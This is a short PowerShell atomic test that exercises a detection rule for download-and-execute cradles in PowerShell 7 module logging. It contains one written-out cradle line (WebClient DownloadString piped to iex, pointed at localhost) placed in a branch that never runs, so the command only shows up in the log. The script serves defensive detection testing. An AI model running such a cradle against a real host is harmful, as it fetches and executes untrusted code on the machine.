# Atomic test - rule f6224ac2-88fe-4a81-9ad5-277cadbda38d, PowerShell 7 variant
#   "PowerShell Download-and-Execute Cradle in Module Logging"  (ps_module 4103)
#
# Runs an inline command in a fresh pwsh.exe (PowerShell 7) with module logging on. The
# cradle sits in a branch that never executes; Get-Date produces the 4103
# record whose ContextInfo carries the command line. Nothing is downloaded.
$ErrorActionPreference = 'Stop'
. "$PSScriptRoot\ps_logging_fixture.ps1"
Invoke-AtomicLoggedPowerShell -Engine pwsh -Logging Module -Command @'
if ($false) { (New-Object Net.WebClient).DownloadString('http://127.0.0.1:9/rustinel-atomic') | iex }; Get-Date | Out-Null
'@
exit 0
